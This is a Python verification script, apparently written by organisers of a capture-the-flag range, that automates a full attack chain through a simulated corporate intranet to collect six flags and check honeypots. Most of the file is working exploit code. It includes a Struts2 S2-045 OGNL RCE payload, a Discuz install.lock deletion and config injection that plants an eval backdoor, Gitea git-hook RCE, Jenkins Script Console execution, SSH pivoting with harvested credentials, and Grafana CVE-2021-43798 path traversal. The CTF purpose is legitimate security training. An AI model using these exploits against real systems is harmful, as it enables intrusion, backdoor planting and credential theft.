#!/usr/bin/env python3
"""杉数科技办公内网 —— 运营方回归脚本（不进入选手视野）。

用法：在能到达实验环境网络的机器上（或经选手接入包的 WireGuard 隧道内）：
    python3 verify_walkthrough.py <portal_ip>

portal_ip 是每个队伍 DMZ 区的 .10（assignment 拓扑输出可见）。脚本以真实选手
路径打完全部 6 个 flag 并做蜜罐/负向断言。环境变量 WT_TESTING=1 时断言
compose 复现环境的固定测试值。

注意：hop2（论坛）的重装注入会改写该代论坛配置，属于一次性动作；
每代环境（reset 后重建）可重新完整执行。
"""


import base64
import http.client as hc
import os
import re
import subprocess
import sys
import time
import urllib.parse

PORTAL = sys.argv[1] if len(sys.argv) > 1 else "10.204.28.10"
_oct = PORTAL.split(".")
assert _oct[3] == "10", f"portal 必须是 dmz 区的 .10，当前: {PORTAL}"
_base = ".".join(_oct[:3])  # 队伍 /24 的前三段

API = _base + ".11"
BLOG = _base + ".12"
FORUM = _base + ".42"
FORUMDB = _base + ".43"
SHARE = _base + ".44"
GITEA = _base + ".74"
JENKINS = _base + ".75"
MONITOR = _base + ".106"
BACKUPDB = _base + ".107"
JUMPHOST = _base + ".138"
COREDB = _base + ".139"

HEX64 = re.compile(r"\b[0-9a-f]{64}\b")
RESULTS = []
FLAGS = {}

# WT_TESTING=1 时断言具体测试值（compose 复现环境）；否则只要求拿到 64-hex。
TESTING = os.environ.get("WT_TESTING") == "1"
EXPECTED = {
    "portal-flag": "1" * 64, "forum-flag": "2" * 64, "gitea-flag": "3" * 64,
    "jenkins-flag": "4" * 64, "monitor-flag": "5" * 64, "coredb-flag": "6" * 64,
}


def flag_ok(name, value):
    if value is None:
        return False
    FLAGS[name] = value
    if TESTING:
        return value == EXPECTED[name]
    return True


def step(name, ok, detail=""):
    RESULTS.append((name, bool(ok), detail))
    print(f"[{'PASS' if ok else 'FAIL'}] {name} {('- ' + detail) if detail else ''}", flush=True)
    return ok


def http(host, port, method, path, body=None, headers=None, timeout=15, raw=False):
    conn = hc.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        data = resp.read()
        return resp.status, (data if raw else data.decode(errors="replace"))
    finally:
        conn.close()


# ---------------------------------------------------------------- S2-045
S2045 = (
    "%{(#nike='multipart/form-data')."
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):"
    "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm))))."
    "(#cmd='__CMD__')."
    "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true))."
    "(#process=#p.start())."
    "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
    "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
)


def _tolerant_read(resp) -> bytes:
    data = bytearray()
    while True:
        try:
            chunk = resp.read(1)
        except Exception:
            break
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def api_exec(cmd, timeout=60):
    """经 portal 反代在 api 上执行命令（S2-045），返回 stdout。"""
    payload = S2045.replace("__CMD__", cmd)
    conn = hc.HTTPConnection(PORTAL, 80, timeout=timeout)
    try:
        conn.request("GET", "/internal/api/v2/", headers={"Content-Type": payload, "User-Agent": "wt"})
        return _tolerant_read(conn.getresponse()).decode(errors="replace")
    finally:
        conn.close()


def api_script(script, timeout=180):
    """把多行脚本送上 api 执行（base64 通道，避开引号转义）。"""
    b64 = base64.b64encode(script.encode()).decode()
    return api_exec(f"echo {b64} | base64 -d | bash", timeout=timeout)


def expect_hex64(text):
    m = HEX64.search(text or "")
    return m.group(0) if m else None


# ---------------------------------------------------------------- hop0
print("== hop0: 侦察 ==", flush=True)
st, body = http(PORTAL, 80, "GET", "/")
step("portal 首页可达", st == 200 and "杉数" in body, f"status={st}")

st, js = http(PORTAL, 80, "GET", "/static/app.js")
has_internal = "/internal/api/v2/" in js
step("JS bundle 藏隐藏路径", st == 200 and has_internal)

st, smap = http(PORTAL, 80, "GET", "/static/app.js.map")
step("sourcemap 泄露内部细节", st == 200 and "INTERNAL_API" in smap and "Struts2" in smap)

# ---------------------------------------------------------------- hop1
print("== hop1: 隐藏反代 → S2-045 RCE（api，root）==", flush=True)
out = api_exec("id")
step("S2-045 经反代 RCE", "uid=0" in out, out.strip()[:60])

flag1 = expect_hex64(api_exec("cat /opt/cyberfield/portal-flag"))
step("flag1 portal-flag", flag_ok("portal-flag", flag1), flag1)

notes = api_exec("cat /opt/app/notes/wiki-backup-202603.txt")
step("api 笔记给论坛地址+员工账号", FORUM in notes and "zhangwei" in notes and "Zw@2024!HR" in notes)
step("api 笔记给监控地址", f"{MONITOR}:3000" in notes)
dbcreds = api_exec("cat /opt/app/scripts/forum-db-sync.sh")
step("api 脚本给论坛库 root 口令", "DZ#Root2024" in dbcreds and FORUMDB in dbcreds)

# ---------------------------------------------------------------- hop2
print("== hop2: 论坛（Discuz：登录→私信→文件删除→重装注入→SUID php）==", flush=True)
forum_script = r'''
set -e
cd /tmp
rm -f cj
B="http://__FORUM__"

# 1) 登录 zhangwei（密码来自 api 笔记）
LOGINPAGE=$(curl -s -c cj "$B/member.php?mod=logging&action=login")
FH=$(printf '%s' "$LOGINPAGE" | grep -o 'name="formhash" value="[^"]*"' | head -1 | cut -d'"' -f4)
LH=$(printf '%s' "$LOGINPAGE" | grep -o 'loginhash=[A-Za-z0-9]*' | head -1 | cut -d= -f2)
curl -s -b cj -c cj -X POST "$B/member.php?mod=logging&action=login&loginsubmit=yes&loginhash=$LH&inajax=1" \
  --data-urlencode "formhash=$FH" --data-urlencode "loginfield=username" \
  --data-urlencode "username=zhangwei" --data-urlencode "password=Zw@2024!HR" \
  --data-urlencode "questionid=0" --data-urlencode "answer=" > login.out
grep -q "succeedhandle" login.out && echo "LOGIN_OK" || { echo "LOGIN_FAIL"; head -c 200 login.out; exit 1; }

# 2) 读私信 → gitea 线索
PM=$(curl -s -b cj "$B/home.php?mod=space&do=pm&subop=view&touid=1")
printf '%s' "$PM" | grep -q "__GITEA__:3000" && echo "PM_GITEA_OK" || echo "PM_GITEA_FAIL"
printf '%s' "$PM" | grep -q "deploy-scripts" && echo "PM_REPO_OK" || echo "PM_REPO_FAIL"
printf '%s' "$PM" | grep -o "UCenter info[^<]*" | head -1
printf '%s' "$PM" | grep -o "代码平台[^<]*" | head -1

# 3) 任意文件删除：删 install.lock（X3.4 公开漏洞）
FH2=$(curl -s -b cj "$B/home.php?mod=spacecp&ac=profile&op=base" | grep -o 'name="formhash" value="[^"]*"' | head -1 | cut -d'"' -f4)
curl -s -b cj -X POST "$B/home.php?mod=spacecp&ac=profile&op=base" \
  --data-urlencode "formhash=$FH2" --data-urlencode "birthprovince=../../install.lock" \
  --data-urlencode "profilesubmit=1" > /dev/null
python -c "import zlib,struct
def chunk(t,d):
    c=t+d; return struct.pack('>I',len(c))+c+struct.pack('>I',zlib.crc32(c)&0xffffffff)
sig=b'\x89PNG\r\n\x1a\n'
ihdr=chunk(b'IHDR',struct.pack('>IIBBBBB',16,16,8,2,0,0,0))
raw=b''.join(b'\x00'+b'\x00\x00\x00'*16 for _ in range(16))
idat=chunk(b'IDAT',zlib.compress(raw))
iend=chunk(b'IEND',b'')
open('/tmp/px.png','wb').write(sig+ihdr+idat+iend)"
curl -s -b cj -X POST "$B/home.php?mod=spacecp&ac=profile&op=base" \
  -F "formhash=$FH2" -F "birthprovince=@/tmp/px.png;type=image/png" -F "profilesubmit=1" > /dev/null
# 删除成功的观测面：/install/ 向导重新可用
curl -s "$B/install/index.php" | grep -q "安装向导" && echo "LOCK_DELETED" || echo "LOCK_STILL_THERE"

# 4) 重装 + 配置注入（dbhost 用泄露的论坛库 root 口令）
rm -f cj2
curl -s -c cj2 "$B/install/index.php" > /dev/null
curl -s -b cj2 -c cj2 "$B/install/index.php?step=1&submit=%E6%88%91%E5%90%8C%E6%84%8F" > /dev/null
curl -s -b cj2 -c cj2 -X POST "$B/install/index.php" --data "step=2&uchidden=" > /dev/null
curl -s -b cj2 -c cj2 -X POST "$B/install/index.php" \
  --data "step=2&install_ucenter=yes&siteinfo[sitename]=X&siteinfo[siteurl]=$B" > /dev/null
curl -s -b cj2 -c cj2 -X POST "$B/install/index.php" \
  --data-urlencode "step=3" --data-urlencode "install_ucenter=yes" \
  --data-urlencode "dbinfo[dbhost]=__FORUMDB__" --data-urlencode "dbinfo[dbname]=dz');@eval(\$_POST[1]);//" \
  --data-urlencode "dbinfo[dbuser]=root" --data-urlencode "dbinfo[dbpw]=DZ#Root2024" \
  --data-urlencode "dbinfo[tablepre]=pre_" --data-urlencode "dbinfo[adminemail]=a@a.com" \
  --data-urlencode "admininfo[username]=admin" --data-urlencode "admininfo[password]=admin123" \
  --data-urlencode "admininfo[password2]=admin123" --data-urlencode "admininfo[email]=a@a.com" > /dev/null
curl -s -b cj2 -c cj2 "$B/install/index.php?method=ext_info" > /dev/null
# 注入成功的观测面：后门可执行命令
curl -s -X POST "$B/api/uc.php" --data-urlencode "1=echo \`id\`;" | grep -q "uid=33" && echo "CONFIG_INJECTED" || echo "INJECT_FAIL"

# 5) 后门触发 + SUID php 读 root flag
RDR=$(printf '<?php readfile("/opt/cyberfield/forum-flag");' | base64 | tr -d "\n")
curl -s -X POST "$B/api/uc.php" --data-urlencode "1=echo \`echo $RDR | base64 -d | tee /tmp/rf.php\`;" > /dev/null
curl -s -X POST "$B/api/uc.php" --data-urlencode "1=echo \`php /tmp/rf.php\`;" | grep -o "[0-9a-f]\{64\}" | head -1
'''
script = forum_script.replace("__FORUM__", FORUM).replace("__FORUMDB__", FORUMDB).replace("__GITEA__", GITEA)
out = api_script(script, timeout=300)
step("论坛登录 zhangwei", "LOGIN_OK" in out, out.strip()[:80])
step("私信给 gitea 地址+仓库线索", "PM_GITEA_OK" in out and "PM_REPO_OK" in out)
step("文件删除 install.lock", "LOCK_DELETED" in out)
step("重装注入 config_ucenter.php", "CONFIG_INJECTED" in out)
flag2 = expect_hex64(out.split("CONFIG_INJECTED")[-1])
step("flag2 forum-flag（SUID php 提权）", flag_ok("forum-flag", flag2), flag2)

# ---------------------------------------------------------------- hop3
print("== hop3: gitea（私有仓库→jenkins 凭据→git hook RCE）==", flush=True)
gitea_script = r'''
set -e
cd /tmp
rm -rf cj3 repo
B="http://__GITEA__:3000"

# 兼容 meta 标签与隐藏 input 两种 csrf 位置
csrf_of() { grep -o "_csrf[\" ]*value=\"[^\"]*\"\|_csrf\" content=\"[^\"]*\"" | head -1 | sed "s/.*value=\"//;s/.*content=\"//;s/\"$//"; }

CSRF=$(curl -s -c cj3 "$B/user/login" | csrf_of)
curl -s -b cj3 -c cj3 -X POST "$B/user/login" \
  --data-urlencode "_csrf=$CSRF" --data-urlencode "user_name=zhangwei" \
  --data-urlencode "password=Zw@2024!HR" -o /dev/null -w "%{http_code}\n" | grep -q 302 && echo "GITEA_LOGIN_OK" || echo "GITEA_LOGIN_FAIL"

curl -s -b cj3 "$B/zhangwei/deploy-scripts/raw/branch/master/secrets.txt" | tee secrets.out | grep -q "ci-deploy" && echo "REPO_SECRETS_OK" || echo "REPO_SECRETS_FAIL"
grep -q "Buidl&Deploy2026!" secrets.out && echo "JENKINS_CREDS_OK" || echo "JENKINS_CREDS_FAIL"

# 自授权 git hook（管理员后台改自己账号）
UIDN=$(curl -s -b cj3 -u "zhangwei:Zw@2024!HR" "$B/api/v1/users/zhangwei" | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
[ -z "$UIDN" ] && UIDN=$(curl -s -b cj3 "$B/admin" | grep -o 'admin/users/[0-9]*' | head -1 | cut -d/ -f3)
CSRF2=$(curl -s -b cj3 "$B/admin/users/$UIDN" | csrf_of)
curl -s -b cj3 -X POST "$B/admin/users/$UIDN" \
  --data-urlencode "_csrf=$CSRF2" --data-urlencode "user_name=zhangwei" \
  --data-urlencode "full_name=" --data-urlencode "email=zhangwei@sxkj.local" \
  --data-urlencode "password=" --data-urlencode "website=" --data-urlencode "location=" \
  --data-urlencode "max_repo_creation=-1" --data-urlencode "active=on" \
  --data-urlencode "admin=on" --data-urlencode "allow_git_hook=on" -o /dev/null
curl -s -b cj3 -o /dev/null -w "%{http_code}" "$B/zhangwei/deploy-scripts/settings/hooks/git/post-receive" | grep -q 200 && echo "HOOK_EDITABLE" || echo "HOOK_NOT_EDITABLE"

# 编辑 post-receive 钩子并推送触发
CSRF3=$(curl -s -b cj3 "$B/zhangwei/deploy-scripts/settings/hooks/git/post-receive" | csrf_of)
curl -s -b cj3 -X POST "$B/zhangwei/deploy-scripts/settings/hooks/git/post-receive" \
  --data-urlencode "_csrf=$CSRF3" --data-urlencode "content=cat /opt/cyberfield/gitea-flag" -o /dev/null
git clone -q "http://zhangwei:Zw%402024%21HR@__GITEA__:3000/zhangwei/deploy-scripts.git" repo
cd repo
git config user.email z@z && git config user.name z && echo x >> README.md
git add . && git commit -qm tick
git push 2>&1 | tee push.out | grep -o "[0-9a-f]\{64\}" | head -1
'''
script = gitea_script.replace("__GITEA__", GITEA)
out = api_script(script, timeout=300)
step("gitea 登录（密码复用论坛）", "GITEA_LOGIN_OK" in out, "")
step("私有仓库藏 jenkins 凭据", "REPO_SECRETS_OK" in out and "JENKINS_CREDS_OK" in out)
step("自授权 git hook 可编辑", "HOOK_EDITABLE" in out)
flag3 = expect_hex64(out.split("HOOK_EDITABLE")[-1])
step("flag3 gitea-flag（hook RCE）", flag_ok("gitea-flag", flag3), flag3)

# ---------------------------------------------------------------- hop4
print("== hop4: jenkins（Script Console → SUID find 提权 → 备份凭据）==", flush=True)
jenkins_script = r'''
set -e
cd /tmp
rm -f cj4
B="http://__JENKINS__:8080"
AUTH="ci-deploy:Buidl&Deploy2026!"

CRUMB_JSON=$(curl -s -c cj4 -u "$AUTH" "$B/crumbIssuer/api/json")
CF=$(printf '%s' "$CRUMB_JSON" | grep -o '"crumbRequestField":"[^"]*"' | cut -d'"' -f4)
CV=$(printf '%s' "$CRUMB_JSON" | grep -o '"crumb":"[^"]*"' | cut -d'"' -f4)
CRUMB="$CF:$CV"
[ -n "$CF" ] && [ -n "$CV" ] && echo "CRUMB_OK" || echo "CRUMB_FAIL"

scriptText() {
  curl -s -b cj4 -u "$AUTH" -H "$CRUMB" -X POST --data-urlencode "script=$1" "$B/scriptText"
}
scriptText 'println "id".execute().text' | tee id.out
grep -q "uid=1000" id.out && echo "JENKINS_RCE_OK" || echo "JENKINS_RCE_FAIL"

scriptText 'def p=["cat","/var/jenkins_home/secrets/jenkins-flag"].execute(); p.waitFor(); println p.text' | tee f4.out
grep -q "[0-9a-f]\{64\}" f4.out && echo "F4_OK" || echo "F4_FAIL"
grep -o "[0-9a-f]\{64\}" f4.out | head -1

scriptText 'def p=["cat","/var/jenkins_home/secrets/backup-account.txt"].execute(); p.waitFor(); println p.text' | tee bak.out
grep -q "backupops" bak.out && grep -q "Jump!2026#Ops" bak.out && echo "BACKUP_CREDS_OK" || echo "BACKUP_CREDS_FAIL"
grep -q "Bak!CoreDB-2026" bak.out && echo "COREDB_CREDS_OK" || echo "COREDB_CREDS_FAIL"
'''
script = jenkins_script.replace("__JENKINS__", JENKINS)
out = api_script(script, timeout=300)
step("jenkins crumb+登录", "CRUMB_OK" in out)
step("scriptText RCE（jenkins 用户）", "JENKINS_RCE_OK" in out)
flag4 = expect_hex64(out.split("F4_OK")[-1]) or expect_hex64(out)
step("flag4 jenkins-flag（Script Console 直读）", "F4_OK" in out and flag_ok("jenkins-flag", flag4), flag4)
step("备份凭据（jenkins 600）", "BACKUP_CREDS_OK" in out and "COREDB_CREDS_OK" in out)

# ---------------------------------------------------------------- hop5
print("== hop5: 受限跳板 → coredb（主 flag）==", flush=True)
hop5_script = r'''
set -e
B="http://__JENKINS__:8080"
AUTH="ci-deploy:Buidl&Deploy2026!"
rm -f cj5
CRUMB_JSON=$(curl -s -c cj5 -u "$AUTH" "$B/crumbIssuer/api/json")
CF=$(printf '%s' "$CRUMB_JSON" | grep -o '"crumbRequestField":"[^"]*"' | cut -d'"' -f4)
CV=$(printf '%s' "$CRUMB_JSON" | grep -o '"crumb":"[^"]*"' | cut -d'"' -f4)
CRUMB="$CF:$CV"

scriptText() {
  curl -s -b cj5 -u "$AUTH" -H "$CRUMB" -X POST --data-urlencode "script=$1" "$B/scriptText"
}

# 跳板执行脚本经 base64 通道写入 jenkins（绕开 groovy/ssh/sql 四层引号）
HOP5_B64="__HOP5_B64__"
scriptText "def p=[\"bash\",\"-c\",\"echo $HOP5_B64 | base64 -d > /tmp/hop5.sh && chmod +x /tmp/hop5.sh\"].execute(); p.waitFor(); println p.exitValue()" > /dev/null
OUT=$(scriptText 'def p=["sh","/tmp/hop5.sh"].execute(); p.waitFor(); println p.text')
printf '%s\n' "$OUT"
printf '%s' "$OUT" | grep -q "[0-9a-f]\{64\}" && echo "F6_OK" || echo "F6_FAIL"
'''
hop5_inner = """#!/bin/sh
{ echo "#!/bin/sh"; echo "echo Jump!2026#Ops"; } > /tmp/ask.sh
chmod +x /tmp/ask.sh
SSH_ASKPASS=/tmp/ask.sh SSH_ASKPASS_REQUIRE=force DISPLAY=:0 \\
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null backupops@%s \\
  "PGPASSWORD=Bak!CoreDB-2026 psql -h %s -U backup_ro -d coredb -t -A -c \\"SELECT value FROM secrets WHERE name='core-master-key'\\"" 2>&1
""" % (JUMPHOST, COREDB)
hop5_b64 = base64.b64encode(hop5_inner.encode()).decode()
script = hop5_script.replace("__JENKINS__", JENKINS).replace("__HOP5_B64__", hop5_b64)
out = api_script(script, timeout=300)
flag6 = expect_hex64(out.split("F6_OK")[-1]) or expect_hex64(out)
step("flag6 coredb-flag（经 jumphost 受限通道）", "F6_OK" in out and flag_ok("coredb-flag", flag6),
     flag6)

# ---------------------------------------------------------------- hop6
print("== hop6: ops 支线 monitor（grafana 路径穿越）==", flush=True)
trav = api_exec("curl -s --path-as-is http://%s:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/monitor-flag" % MONITOR)
flag5 = expect_hex64(trav)
step("flag5 monitor-flag（CVE-2021-43798）", flag_ok("monitor-flag", flag5), flag5)

# ---------------------------------------------------------------- 蜜罐/负向
print("== honeypot & 负向断言 ==", flush=True)
st, body = http(BLOG, 80, "GET", "/")
step("blog 蜜罐可达（Drupal 指纹）", st == 200 and "Drupal 7" in body)
st, fake = http(BLOG, 80, "GET", "/FLAG-2023-BACKUP.txt")
fake1 = expect_hex64(fake)
step("blog 假 flag 就位", st == 200 and fake1 is not None)
step("blog 假 flag ≠ 任一真值", fake1 not in FLAGS.values())

try:
    mysql_out = subprocess.run(
        ["mysql", "-h", BACKUPDB, "-uroot", "-p123456", "backup", "-e", "SELECT * FROM flag"],
        capture_output=True, text=True, timeout=30)
    fake2 = expect_hex64(mysql_out.stdout)
    step("backupdb 蜜罐弱口令可进", mysql_out.returncode == 0)
    step("backupdb 假 flag 就位且 ≠ 任一真值", fake2 is not None and fake2 not in FLAGS.values())
except FileNotFoundError:
    # 无 mysql 客户端（如 e2e 宿主）：退化为 banner 可达性检查。
    import socket as _socket
    try:
        with _socket.create_connection((BACKUPDB, 3306), timeout=10) as _s:
            banner = _s.recv(64)
        step("backupdb 蜜罐可达（mysql banner）", b"5.7" in banner)
    except Exception:
        step("backupdb 蜜罐可达（mysql banner）", False)

def blocked(host, port):
    try:
        http(host, port, "GET", "/", timeout=6)
        return False
    except Exception:
        return True

step("负向：入口不可直达 api:8080", blocked(API, 8080))
step("负向：入口不可直达 forum:80", blocked(FORUM, 80))
step("负向：入口不可直达 gitea:3000", blocked(GITEA, 3000))
step("负向：入口不可直达 jenkins:8080", blocked(JENKINS, 8080))
step("负向：入口不可直达 monitor:3000", blocked(MONITOR, 3000))
step("负向：入口不可直达 coredb:5432", blocked(COREDB, 5432))
step("负向：入口不可直达 jumphost:22", blocked(JUMPHOST, 22))

out = api_exec('timeout 5 bash -c "echo > /dev/tcp/%s/22" && echo OPEN || echo BLOCKED' % JUMPHOST)
step("负向：api 不可到 jumphost:22", "BLOCKED" in out)
out = api_exec('timeout 5 bash -c "echo > /dev/tcp/%s/5432" && echo OPEN || echo BLOCKED' % COREDB)
step("负向：api 不可到 coredb:5432", "BLOCKED" in out)

# blog 蜜罐隔离验证：在 blog 上（经 drupalgeddon 太重，改为网络层断言由 ACL 覆盖）

import json as _json
print("FLAGS_JSON " + _json.dumps(FLAGS), flush=True)
print("== 汇总 ==", flush=True)
fails = [n for n, ok, _ in RESULTS if not ok]
print(f"total={len(RESULTS)} pass={len(RESULTS)-len(fails)} fail={len(fails)}", flush=True)
for n in fails:
    print(f"  FAILED: {n}", flush=True)
sys.exit(1 if fails else 0)
